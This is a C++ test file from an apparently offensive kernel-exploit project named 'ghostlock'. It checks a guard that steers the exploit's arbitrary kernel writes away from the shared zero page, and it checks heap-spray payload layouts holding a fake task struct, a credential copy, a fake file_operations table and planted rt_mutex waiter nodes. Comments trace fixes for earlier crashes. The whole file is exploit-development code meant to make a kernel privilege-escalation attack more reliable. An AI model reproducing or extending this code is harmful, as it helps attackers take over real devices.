/* pass6 fixed-vector tests for the fail-closed write guard:
 *
 *  1. zero-page hard-reject (crash #11): empty_zero_page is the userspace
 *     zero-fill source page; any target overlapping it must be rejected BEFORE
 *     the image-span admit that hid the pass5 miss.
 *  2. eviction layout (crash #11 fix): the fake-lock slot area lives on the
 *     sprayed page and must not collide with any stamped payload region of
 *     either payload layout (select/compact and TCP fallback). */
#include "attack/write_guard.hpp"
#include "kernel/target_constants.hpp"
#include "memory/payload_builder.h"

#include <cassert>
#include <cstddef>
#include <cstdint>
#include <cstring>
#include <iterator>
#include <utility>
#include <vector>

using namespace ghostlock;

namespace {
    /* The sent payload is laid out at chunk offset + SKB_DATA_DELTA; the
     * stamped regions below are expressed as in-page offsets of
     * heap.current.base (= chunk base). */
    constexpr long long kPayloadDelta = -0xe80LL;

    constexpr std::uintptr_t page_off(std::size_t payload_off) {
        return static_cast<std::uintptr_t>(
                static_cast<long long>(payload_off) + kPayloadDelta);
    }

    struct Region {
        std::uintptr_t lo;
        std::uintptr_t hi; /* exclusive */
    };

    /* Stamped regions of the select/compact layout (from kernel/target.h
     * waiter/task constants and the payload builder). */
    constexpr Region kSelectStamps[] = {
        {page_off(target::payload::kLockOffset),
         page_off(target::payload::kLockOffset) + 0x20},           /* lock zeros */
        {page_off(target::payload::kFileOperationsOffset),
         page_off(target::payload::kFileOperationsOffset) + 0x100}, /* fops table */
        {page_off(target::payload::kCredentialCopyOffset),
         page_off(target::payload::kCredentialCopyOffset) + 0x100}, /* cred copy */
        {page_off(target::payload::kWaiterOffset),
         page_off(target::payload::kWaiterOffset) + 0x70},          /* waiter */
        {page_off(target::payload::kRightNodeOffset),
         page_off(target::payload::kRightNodeOffset) + 0x20},       /* right node */
        {page_off(target::payload::kLeftNodeOffset),
         page_off(target::payload::kLeftNodeOffset) + 0x20},        /* left node */
        /* fake_task: usage@0x40 .. pi_blocked_on@0x938 (+8) */
        {page_off(target::payload::kFakeTaskOffset),
         page_off(target::payload::kFakeTaskOffset) + 0x940},
    };

    /* Stamped regions of the TCP-fallback payload layout (delta 0). */
    constexpr Region kTcpStamps[] = {
        {target::payload::kLockOffset, target::payload::kLockOffset + 0x20},
        {target::payload::kWaiterOffset, target::payload::kWaiterOffset + 0x70},
        {target::payload::kTcpFakeTaskOffset,
         target::payload::kTcpFakeTaskOffset + 0x940},
        {target::payload::kTcpCredentialCopyOffset,
         target::payload::kTcpCredentialCopyOffset + 0x100},
    };

    bool overlaps(std::uintptr_t lo, std::uintptr_t hi, const Region &r) {
        return lo < r.hi && r.lo < hi;
    }
} // namespace

static void test_zero_page_hard_reject() {
    constexpr std::uintptr_t zp = 0xffffffc08298e000ULL; /* empty_zero_page alias */
    constexpr std::uintptr_t img_lo = 0xffffffc080000000ULL;
    constexpr std::uintptr_t img_hi = 0xffffffc090000000ULL;
    constexpr std::uintptr_t map_lo = 0xffffff8000000000ULL;
    constexpr std::uintptr_t map_hi = 0xffffff9000000000ULL;
    const attack::WriteTargetProof none{};

    /* Inside the zero page: always reject, class=zero-page, even when the
     * pass5 image span would have admitted it (the crash #11 miss). */
    for (std::uintptr_t off : {std::uintptr_t{0}, std::uintptr_t{0x40},
                               std::uintptr_t{0xff8}}) {
        const auto v = attack::classify_write_target(
                zp + off, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "zero-page") == 0);
        assert(!v.allowed);
        assert(std::strcmp(v.reason, "zero-page-shared") == 0);
    }

    /* Precedence: zero-page rejects even where sprayed / image / struct proof
     * would otherwise admit. */
    const attack::WriteTargetProof cover{zp, 0x1000};
    {
        const auto v = attack::classify_write_target(
                zp + 0x40, 8, img_lo, img_hi, zp, zp + 0x1000, map_lo, map_hi,
                zp, cover);
        assert(std::strcmp(v.klass, "zero-page") == 0 && !v.allowed);
    }

    /* Boundary: a span reaching into the page from below is rejected too. */
    {
        const auto v = attack::classify_write_target(
                zp - 8, 16, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "zero-page") == 0 && !v.allowed);
    }
    /* A span ending exactly at the page start is NOT zero-page. */
    {
        const auto v = attack::classify_write_target(
                zp - 8, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "zero-page") != 0);
    }
    /* A span starting exactly at the page end is NOT zero-page. */
    {
        const auto v = attack::classify_write_target(
                zp + 0x1000, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "zero-page") != 0);
    }
    /* zero_base == 0 (profile without empty_zero_page): the class is inactive
     * and the span admits as image exactly as in pass5. */
    {
        const auto v = attack::classify_write_target(
                zp, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, 0, none);
        assert(std::strcmp(v.klass, "image") == 0 && v.allowed);
    }

    /* Regression: the pass5 hierarchy below the new class is unchanged. */
    {
        const auto v = attack::classify_write_target(
                0x12340000, 8, img_lo, img_hi, 0x12340000, 0x12350000,
                map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "sprayed") == 0 && v.allowed);
    }
    {
        const auto v = attack::classify_write_target(
                img_lo + 0x10, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "image") == 0 && v.allowed);
    }
    {
        const auto v = attack::classify_write_target(
                0xffffff8012340000ULL, 8, img_lo, img_hi, 0, 0, map_lo, map_hi,
                zp, none);
        assert(std::strcmp(v.klass, "direct-map-alias") == 0 && !v.allowed);
    }
    {
        const auto v = attack::classify_write_target(
                0x400000, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "other") == 0 && !v.allowed);
    }
}

static void test_eviction_layout() {
    constexpr std::uintptr_t base = 0x12340000;
    /* The task's floor: the lock area starts at or above +0x500. */
    assert(attack::kSprayLockAreaBase >= 0x500);

    /* Budget-44 slot run (select_stack_route's fail-closed budget) stays on
     * the first payload chunk and inside the sprayed span. */
    constexpr std::uint32_t kBudget = 44;
    const std::uintptr_t area_lo = attack::spray_lock_slot(base, 0);
    const std::uintptr_t area_hi =
            attack::spray_lock_slot(base, kBudget - 1) + attack::kSprayLockSlotSpan;
    assert(area_lo == base + 0x2000);
    assert(area_lo == base + attack::kSprayLockAreaBase);
    assert(area_hi <= base + 0x8000);       /* first ORDER3 chunk */
    assert(area_hi <= base + 0x10000);      /* SKB_SEND_SIZE span */

    std::uintptr_t prev = 0;
    for (std::uint32_t i = 0; i < kBudget; i++) {
        const std::uintptr_t slot = attack::spray_lock_slot(base, i);
        const std::uintptr_t dirty_lo = slot;
        const std::uintptr_t dirty_hi = slot + attack::kSprayLockSlotSpan;
        /* Fresh slot per invocation: strictly advancing, no overlap with the
         * previous slot's dirty area. */
        assert(prev == 0 || dirty_lo >= prev + attack::kSprayLockSlotSpan);
        assert(slot >= base + 0x500);
        prev = slot;
        /* No collision with either layout's stamped regions. */
        for (const Region &r : kSelectStamps) {
            assert(!overlaps(dirty_lo, dirty_hi, r));
        }
        for (const Region &r : kTcpStamps) {
            assert(!overlaps(dirty_lo, dirty_hi, r));
        }
        /* Never the zero-fill source page region at the page base (crash #9
         * residue zone) and never the tree/value slots the erase relink
         * writes (base+0x100/+0x108). */
        assert(dirty_lo >= base + 0x110);
    }

    /* The rotation only wraps after kSprayLockSlotRotation uses; the budget
     * must stay under it so a route run never reuses a dirty slot. */
    assert(kBudget < attack::kSprayLockSlotRotation);
    /* Rotation wrap-around works as designed (slot 64 == slot 0). */
    assert(attack::spray_lock_slot(base, 64) == attack::spray_lock_slot(base, 0));
}

/* pass6.1: the payload image "readback" scan. Stamps of both payload layouts
 * are expressed as BUFFER offsets (= payload offsets: kLockOffset 0xe80 etc.,
 * see DIAGNOSIS6.md §2.1). */
namespace {
    constexpr Region kSelectBufferStamps[] = {
        {target::payload::kLockOffset, target::payload::kLockOffset + 0x20},
        {target::payload::kFileOperationsOffset,
         target::payload::kFileOperationsOffset + 0x100},
        {target::payload::kCredentialCopyOffset,
         target::payload::kCredentialCopyOffset + 0x100},
        {target::payload::kWaiterOffset, target::payload::kWaiterOffset + 0x70},
        {target::payload::kRightNodeOffset,
         target::payload::kRightNodeOffset + 0x20},
        {target::payload::kLeftNodeOffset,
         target::payload::kLeftNodeOffset + 0x20},
        {target::payload::kFakeTaskOffset,
         target::payload::kFakeTaskOffset + 0x940},
    };

    constexpr Region kTcpBufferStamps[] = {
        {target::payload::kLockOffset, target::payload::kLockOffset + 0x20},
        {target::payload::kWaiterOffset, target::payload::kWaiterOffset + 0x70},
        {target::payload::kTcpFakeTaskOffset,
         target::payload::kTcpFakeTaskOffset + 0x940},
        {target::payload::kTcpCredentialCopyOffset,
         target::payload::kTcpCredentialCopyOffset + 0x100},
    };

    constexpr std::size_t kPayloadBytes =
            static_cast<std::size_t>(attack::kPayloadChunkSize *
                                     attack::kPayloadChunks);

    void mark_stamps(unsigned char *buf, const Region *stamps, std::size_t n) {
        for (std::size_t c = 0; c < attack::kPayloadChunks; c++) {
            for (std::size_t r = 0; r < n; r++) {
                for (std::uintptr_t off = stamps[r].lo; off < stamps[r].hi; off++) {
                    buf[c * attack::kPayloadChunkSize + off] = 0xA5;
                }
            }
        }
    }
} // namespace

/* Zeroess invariant: with either layout's stamps materialized in the payload
 * image, every source window of the 44-slot run reads zero (and the union of
 * both layouts too). */
/* pass6.5: the slot window carries the planted rt_mutex header - the
 * invariant is now "matches the plant", checked per layout (the plant is
 * delta-specific) with the layout stamps present (collision guard). */
static void test_slot_plant_invariant() {
    constexpr std::uintptr_t base = 0x12340000;
    const std::pair<long long, const char *> layouts[2] = {
        {attack::kPayloadDeltaSelect, "select"},
        {attack::kPayloadDeltaTcp, "tcp"},
    };
    for (const auto &layout : layouts) {
        const long long delta = layout.first;
        std::vector<unsigned char> buf(kPayloadBytes, 0);
        if (delta == attack::kPayloadDeltaSelect) {
            mark_stamps(buf.data(), kSelectBufferStamps,
                        std::size(kSelectBufferStamps));
        } else {
            mark_stamps(buf.data(), kTcpBufferStamps,
                        std::size(kTcpBufferStamps));
        }
        /* mirror the planter: headers at every slot window, nodes at the node
         * area, at the active delta, both chunk copies */
        for (std::uint32_t i = 0; i < attack::kSprayLockSlotRotation; i++) {
            const std::uintptr_t slot = attack::spray_lock_slot(base, i);
            const std::uintptr_t node = attack::rt_mutex_node_va(base, i);
            unsigned char hdr[attack::kRtMutexHeaderSize];
            unsigned char nd[attack::kRtMutexNodeSize];
            const memory::RtMutexHeaderSpec hs{node, 0};
            const memory::RtMutexWaiterSpec ns{
                    node, slot, base + 0x400000, 140};
            assert(memory::build_rt_mutex_header(
                    {reinterpret_cast<std::byte *>(hdr), sizeof hdr}, hs));
            assert(memory::build_rt_mutex_waiter_node(
                    {reinterpret_cast<std::byte *>(nd), sizeof nd}, ns));
            for (std::size_t c = 0; c < attack::kPayloadChunks; c++) {
                const auto at = [&](std::uintptr_t off) {
                    const long long b = static_cast<long long>(off) - delta +
                                        static_cast<long long>(
                                                c * attack::kPayloadChunkSize);
                    assert(b >= 0 &&
                           static_cast<std::size_t>(b) + 0x50 <= buf.size());
                    return static_cast<std::size_t>(b);
                };
                std::memcpy(buf.data() + at(slot - base), hdr, sizeof hdr);
                std::memcpy(buf.data() + at(node - base), nd, sizeof nd);
            }
        }
        /* every slot window and node span matches the plant exactly */
        for (std::uint32_t i = 0; i < 44; i++) {
            const std::uintptr_t slot = attack::spray_lock_slot(base, i);
            const std::uintptr_t node = attack::rt_mutex_node_va(base, i);
            unsigned char hdr[attack::kRtMutexHeaderSize];
            unsigned char nd[attack::kRtMutexNodeSize];
            const memory::RtMutexHeaderSpec hs{node, 0};
            const memory::RtMutexWaiterSpec ns{
                    node, slot, base + 0x400000, 140};
            (void) memory::build_rt_mutex_header(
                    {reinterpret_cast<std::byte *>(hdr), sizeof hdr}, hs);
            (void) memory::build_rt_mutex_waiter_node(
                    {reinterpret_cast<std::byte *>(nd), sizeof nd}, ns);
            assert(attack::source_window_first_mismatch(
                           buf.data(), buf.size(), delta, slot - base,
                           attack::kSprayLockSlotStride, hdr, sizeof hdr) ==
                   attack::kSlotZeroOk);
            assert(attack::source_window_first_mismatch(
                           buf.data(), buf.size(), delta, node - base,
                           sizeof nd, nd, sizeof nd) == attack::kSlotZeroOk);
        }
        /* an unplanted window (offset 0: the legacy header area) must NOT
         * match a slot header - the check is not vacuous */
        {
            unsigned char hdr[attack::kRtMutexHeaderSize] = {0};
            hdr[0] = 0x11;
            assert(attack::source_window_first_mismatch(
                           buf.data(), buf.size(), delta, 0, 0x40, hdr,
                           sizeof hdr) != attack::kSlotZeroOk);
        }
        /* a single flipped plant byte is detected at its offset */
        {
            const std::size_t at =
                    static_cast<std::size_t>(static_cast<long long>(
                            attack::spray_lock_slot(base, 3) - base) -
                                             delta);
            buf[at + 0x08] ^= 0x01;
            unsigned char hdr[attack::kRtMutexHeaderSize];
            const memory::RtMutexHeaderSpec hs{
                    attack::rt_mutex_node_va(base, 3), 0};
            (void) memory::build_rt_mutex_header(
                    {reinterpret_cast<std::byte *>(hdr), sizeof hdr}, hs);
            assert(attack::source_window_first_mismatch(
                           buf.data(), buf.size(), delta,
                           attack::spray_lock_slot(base, 3) - base,
                           attack::kSprayLockSlotStride, hdr, sizeof hdr) == 8);
            buf[at + 0x08] ^= 0x01;
        }
    }
}

/* Check logic: detection + off, rotation to the next fresh slot, bounded
 * abort, unmapped-window and empty-draw fail-closed paths. The window check
 * is injected (pass6.5: the route supplies the plant-match scanner). */
static void test_slot_zerocheck_logic() {
    constexpr std::uintptr_t base = 0x12340000;

    /* Clean payload: first drawn slot passes, exactly one attempt. */
    {
        std::uint32_t cursor = 0;
        std::size_t rejects = 0;
        const auto pick = attack::pick_lock_slot(
            [&]() { return attack::spray_lock_slot(base, cursor++); },
            [&](std::uintptr_t) { return attack::kSlotZeroOk; },
            [&](std::uintptr_t, std::size_t) { rejects++; },
            4);
        assert(pick.ok);
        assert(pick.slot == attack::spray_lock_slot(base, 0));
        assert(pick.attempts == 1);
        assert(rejects == 0);
    }

    /* A dirty slot 0 (planted byte at slot-relative k): reported off=k, and
     * the next fresh slot (rotation) wins. */
    {
        const std::size_t planted_off = 0x11;
        std::uint32_t cursor = 0;
        std::size_t rejects = 0;
        std::size_t reported_off = attack::kSlotZeroOk;
        const auto pick = attack::pick_lock_slot(
            [&]() { return attack::spray_lock_slot(base, cursor++); },
            [&](std::uintptr_t slot) {
                return slot == attack::spray_lock_slot(base, 0) ? planted_off
                                                                : attack::kSlotZeroOk;
            },
            [&](std::uintptr_t slot, std::size_t bad_off) {
                rejects++;
                reported_off = bad_off;
                assert(slot == attack::spray_lock_slot(base, 0));
            },
            4);
        assert(pick.ok);
        assert(pick.slot == attack::spray_lock_slot(base, 1));
        assert(pick.attempts == 2);
        assert(rejects == 1);
        assert(reported_off == planted_off);
        assert(pick.bad_off == planted_off);
    }

    /* All four slots dirty: bounded attempts, ok=false, every rejection
     * reported. */
    {
        std::uint32_t cursor = 0;
        std::size_t rejects = 0;
        const auto pick = attack::pick_lock_slot(
            [&]() { return attack::spray_lock_slot(base, cursor++); },
            [&](std::uintptr_t) { return std::size_t{3}; },
            [&](std::uintptr_t, std::size_t) { rejects++; },
            4);
        assert(!pick.ok);
        assert(pick.slot == 0);
        assert(pick.attempts == 4);
        assert(rejects == 4);
        assert(pick.bad_off == 3);
    }

    /* A window outside the payload buffer fails closed (unmapped). */
    {
        std::vector<unsigned char> small(0x100, 0);
        unsigned char exp[attack::kRtMutexHeaderSize] = {0};
        assert(attack::source_window_first_mismatch(
                       small.data(), small.size(), attack::kPayloadDeltaSelect,
                       attack::spray_lock_slot(0, 0),
                       attack::kSprayLockSlotStride, exp, sizeof exp) ==
               attack::kSlotZeroUnknown);
        assert(attack::source_window_first_mismatch(
                       nullptr, kPayloadBytes, attack::kPayloadDeltaSelect,
                       0x2000, 0x40, exp, sizeof exp) ==
               attack::kSlotZeroUnknown);
    }

    /* A draw failure (slot 0) aborts without proceeding. */
    {
        std::size_t rejects = 0;
        const auto pick = attack::pick_lock_slot(
            []() -> std::uintptr_t { return 0; },
            [&](std::uintptr_t) { return attack::kSlotZeroOk; },
            [&](std::uintptr_t, std::size_t) { rejects++; },
            4);
        assert(!pick.ok);
        assert(pick.attempts == 0);
        assert(pick.bad_off == attack::kSlotZeroUnknown);
        assert(rejects == 0);
    }

    /* Pure scan basics (window match + zero scan). */
    {
        const unsigned char clean[4] = {0, 0, 0, 0};
        assert(attack::slot_region_first_nonzero(clean, 4) == attack::kSlotZeroOk);
        const unsigned char dirty[4] = {0, 0, 7, 0};
        assert(attack::slot_region_first_nonzero(dirty, 4) == 2);
        unsigned char exp[4] = {1, 0, 0, 0};
        assert(attack::slot_window_first_mismatch(clean, 4, exp, 1) == 0);
        const unsigned char planted[4] = {1, 0, 0, 0};
        assert(attack::slot_window_first_mismatch(planted, 4, exp, 1) ==
               attack::kSlotZeroOk);
        const unsigned char dirty_tail[4] = {1, 0, 2, 0};
        assert(attack::slot_window_first_mismatch(dirty_tail, 4, exp, 1) == 2);
    }
}

int32_t main() {
    test_zero_page_hard_reject();
    test_eviction_layout();
    test_slot_plant_invariant();
    test_slot_zerocheck_logic();
    return 0;
}
